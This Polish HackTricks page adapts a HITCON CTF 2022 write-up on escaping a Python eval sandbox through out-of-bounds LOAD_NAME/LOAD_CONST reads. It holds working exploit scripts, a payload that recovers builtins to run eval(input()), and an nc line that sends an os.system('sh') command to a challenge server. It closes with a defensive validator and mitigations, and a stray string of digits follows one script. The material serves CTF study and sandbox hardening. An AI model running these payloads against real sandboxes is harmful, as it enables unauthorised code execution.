# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>Odczyt poza zakresem (OOB) w opcode’ach LOAD_NAME / LOAD_CONST

{{#include ../../../banners/hacktricks-training.md}}

Ta strona adaptuje oryginalny opis rozwiązania Splitline do HITCON CTF 2022 „V O I D” oraz łańcuch exploita.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>W skrócie <a href="#tldr-2" id="tldr-2"></a>

Operand `LOAD_NAME` lub `LOAD_CONST` może odczytać dane spoza celowo skróconej krotki `co_names` lub `co_consts`. W tym zadaniu używa się nieosiągalnych nazw-wypełniaczy, aż pobliski wpis zawiera przydatny atrybut, taki jak `__getattribute__`.<sup>[[1]](#references)</sup>

Pozostała część payloadu ponownie wykorzystuje odzyskaną nazwę, aby ominąć sandbox.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>Omówienie <a href="#overview-1" id="overview-1"></a>

Kod opakowujący zadanie jest krótki: kompiluje jedno wyrażenie, a następnie je oblicza:<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

Wejście jest kompilowane do obiektu kodu Pythona, po czym opakowujący kod zastępuje jego `co_consts` i `co_names` pustymi krotkami przed wywołaniem `eval`.<sup>[[1]](#references)[[5]](#references)</sup>

Każda wygenerowana instrukcja, która nadal indeksuje jedną z tych tablic, może spowodować awarię interpretera lub ujawnić wskaźnik do sąsiedniego obiektu — zależnie od kompilacji.<sup>[[1]](#references)</sup>

### Odczyt poza zakresem <a href="#out-of-bound-read" id="out-of-bound-read"></a>

Jak dochodzi do błędu segmentacji?

Dla wyrażenia listowego, takiego jak `[a, b, c]`, kompilator emituje instrukcje `LOAD_NAME` z kolejnymi operandami:<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

Jeśli `co_names` zostanie zastąpione przez `()`, kod bajtowy nadal zawiera `LOAD_NAME 2`; niekontrolowany dostęp do krotki może więc pobrać wskaźnik spoza niej, zamiast zgłosić `IndexError`.<sup>[[1]](#references)[[3]](#references)</sup>

`LOAD_NAME` i `LOAD_CONST` to podstawowe prymitywy w tym przypadku: ich całkowite operandy wybierają odpowiednio wpisy w `co_names` i `co_consts`.<sup>[[1]](#references)[[2]](#references)</sup>

W mechanizmie dyspozycji CPythona `LOAD_CONST` pobiera wybrany wpis krotki i umieszcza go na stosie; kompilacje wydaniowe używają niekontrolowanego akcesora krotki:<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

Sprawdzaj rosnące wartości operandów `LOAD_NAME` w docelowym interpreterze, aby znaleźć użyteczne wpisy. Splitline zaobserwował w środowisku zadania przydatne przesunięcia powyżej 700, ale układ zależy od kompilacji; debugger może pomóc w sprawdzeniu sąsiedniej pamięci.<sup>[[1]](#references)</sup>

### Tworzenie exploita <a href="#generating-the-exploit" id="generating-the-exploit"></a>

Gdy przesunięcie daje użyteczną nazwę, umieść odczyt poza zakresem w nieosiągalnym wyrażeniu i odwołaj się do tego samego miejsca w `co_names` w osiągalnym dostępie do atrybutu.<sup>[[1]](#references)</sup>

Na przykład, jeśli przesunięcie 5 daje `__getattribute__`, pozostaw tę nazwę w slocie 5, a przydatne wyszukiwanie umieść w fałszywej gałęzi:<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> Odzyskany tekst nie musi być równy `__getattribute__`; w slocie może znaleźć się dowolny identyfikator przydatny dla payloadu.<sup>[[1]](#references)</sup>

Jak pokazuje deasemblacja, kompilator ponownie wykorzystuje ten sam slot `co_names` dla powtarzających się wystąpień tej samej nazwy:<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

Ponieważ `LOAD_ATTR` również rozwiązuje nazwę za pośrednictwem `co_names`, osiągalna gałąź może ponownie wykorzystać ten slot; spakowane operandy w nowszych wersjach CPythona opisano w poniższych uwagach dotyczących wersji.<sup>[[1]](#references)[[2]](#references)</sup>

Małe nieujemne liczby całkowite można uzyskać z wyrażeń logicznych bez użycia stałych:<sup>[[1]](#references)</sup>

- 0: nie \[\[]]
- 1: nie \[]
- 2: (nie \[]) + (nie \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>Skrypt exploita <a href="#exploit-script-1" id="exploit-script-1"></a>

Oryginalny exploit używał nazw zamiast stałych, aby zmieścić się w limicie długości narzuconym przez zadanie.<sup>[[1]](#references)</sup>

Ten helper przeszukuje możliwe przesunięcia nazw, tworząc obiekt kodu z pustą krotką `co_names`.<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

Poniższy generator mapuje odzyskane przesunięcia na nazwy i emituje ładunek na poziomie kodu źródłowego.<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

Na wysokim poziomie wygenerowany ładunek pobiera zmienne globalne funkcji, odzyskuje `builtins` i wywołuje `eval(input())`.<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>Informacje o wersjach i podatne kody operacji (Python 3.11–3.13)

- W CPythonie 3.11–3.13 instrukcje nadal używają argumentów całkowitych do indeksowania tabel stałych i nazw obiektu kodu. Jeśli którakolwiek z krotek jest krótsza niż indeks, do którego odwołuje się instrukcja, niekontrolowany dostęp może odczytać sąsiedni wskaźnik obiektu i spowodować awarię lub operować na tym obiekcie; dokładne zachowanie zależy od kompilacji interpretera.<sup>[[2]](#references)[[3]](#references)</sup>
  - `LOAD_CONST consti` oraz (od 3.12) `RETURN_CONST consti` odczytują `co_consts[consti]`.<sup>[[2]](#references)</sup>
  - Bezpośrednimi użytkownikami tabeli nazw są `LOAD_NAME`, `STORE_NAME`, `DELETE_NAME`, `STORE_GLOBAL`, `DELETE_GLOBAL`, `IMPORT_NAME`, `IMPORT_FROM`, `STORE_ATTR`, `DELETE_ATTR`, oraz (od 3.12) `LOAD_FROM_DICT_OR_GLOBALS`.<sup>[[2]](#references)</sup>
  - `LOAD_GLOBAL namei` i `LOAD_ATTR namei` używają `co_names[namei >> 1]`; najmłodszy bit kontroluje udokumentowane zachowanie NULL/metoda. (Od 3.12) `LOAD_SUPER_ATTR namei` używa `co_names[namei >> 2]` i koduje dwie flagi w najmłodszych bitach.<sup>[[2]](#references)</sup>
- Python 3.11+ wprowadził adaptacyjne/podręczne pamięci podręczne, które dodają ukryte wpisy `CACHE` między instrukcjami. Przy ręcznym tworzeniu kodu bajtowego trzeba uwzględnić te wpisy podczas budowania `co_code`.<sup>[[2]](#references)</sup>

W praktyce układ kodu bajtowego i odzyskane przesunięcia zależą od wydania i kompilacji. Zanim zaczniesz polegać na tej technice i wygenerowanym ładunku, przetestuj je na docelowej wersji CPythona.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>Szybki skaner przydatnych indeksów OOB (zgodny z 3.11+/3.12+)

Jeśli wolisz bezpośrednio sondować interesujące obiekty za pomocą kodu bajtowego, zamiast korzystać z kodu wysokiego poziomu, możesz generować minimalne obiekty kodu i sprawdzać indeksy metodą brute force. Poniższy helper wstawia pamięci podręczne inline zgodnie z metadanymi `dis` docelowego interpretera.<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

Uwagi
- Aby sondować nazwy, zamień `LOAD_CONST` na `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR` i dostosuj użycie stosu oraz spakowany argument do docelowego kodu operacji.<sup>[[2]](#references)</sup>
- W razie potrzeby użyj `EXTENDED_ARG` lub wielu bajtów `arg`, aby uzyskać indeksy >255. Ten helper emituje tylko najmłodszy bajt argumentu, więc większe indeksy wymagają ręcznego konstruowania bajtów lub wielu operacji ładowania.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>Minimalny wzorzec RCE wykorzystujący wyłącznie kod bajtowy (OOB w co_consts → builtins → eval/input)

Gdy zidentyfikujesz indeks `co_consts`, który wskazuje moduł builtins, możesz odtworzyć `eval(input())` bez `co_names`, manipulując stosem. Materiały z oficjalnego CTF B01lers 2024 `awpcode` opisują ten sam wzorzec odczytu OOB.<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

To podejście oparte wyłącznie na stosie jest przydatne, gdy zadanie daje bezpośrednią kontrolę nad `co_code`, a jednocześnie wymusza `co_consts=()` i `co_names=()`; pozwala uniknąć sztuczek na poziomie kodu źródłowego i tworzyć małe ładunki za pomocą operacji na stosie kodu bajtowego oraz konstruktorów krotek.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>Kontrole ochronne i sposoby ograniczania ryzyka w piaskownicach

Jeśli tworzysz piaskownicę Pythona, która kompiluje lub wykonuje niezaufany kod, nie polegaj na tym, że CPython sprawdza zakres indeksów krotek używanych przez bajtkod. Przed wykonaniem sprawdzaj obiekty kodu.<sup>[[2]](#references)[[3]](#references)</sup>

Praktyczny walidator (odrzuca dostęp poza zakresem do co_consts/co_names).<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

Dodatkowe pomysły na ograniczenie ryzyka
- Nie zezwalaj na dowolne użycie `CodeType.replace(...)` na niezaufanych danych wejściowych ani dodaj rygorystyczne kontrole strukturalne wynikowego obiektu kodu.
- Rozważ uruchamianie niezaufanego kodu w osobnym procesie z piaskownicą na poziomie systemu operacyjnego (seccomp, obiekty zadań, kontenery), zamiast polegać na semantyce CPythona.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Opis rozwiązania Splitline do HITCON CTF 2022 „V O I D” (źródło tej techniki i ogólny łańcuch exploita)](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Dokumentacja `dis` w Pythonie 3.13 (indeksy bajtkodu, spakowane operandy nazw i pamięci podręczne inline)](https://docs.python.org/3.13/library/dis.html)
- [3] [Makra dostępu do krotek w CPythonie 3.13.5 (`GETITEM`)](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [Opis zadania `awpcode` z B01lers CTF 2024 (CygnusX)](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [API C Pythona: obiekty kodu](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
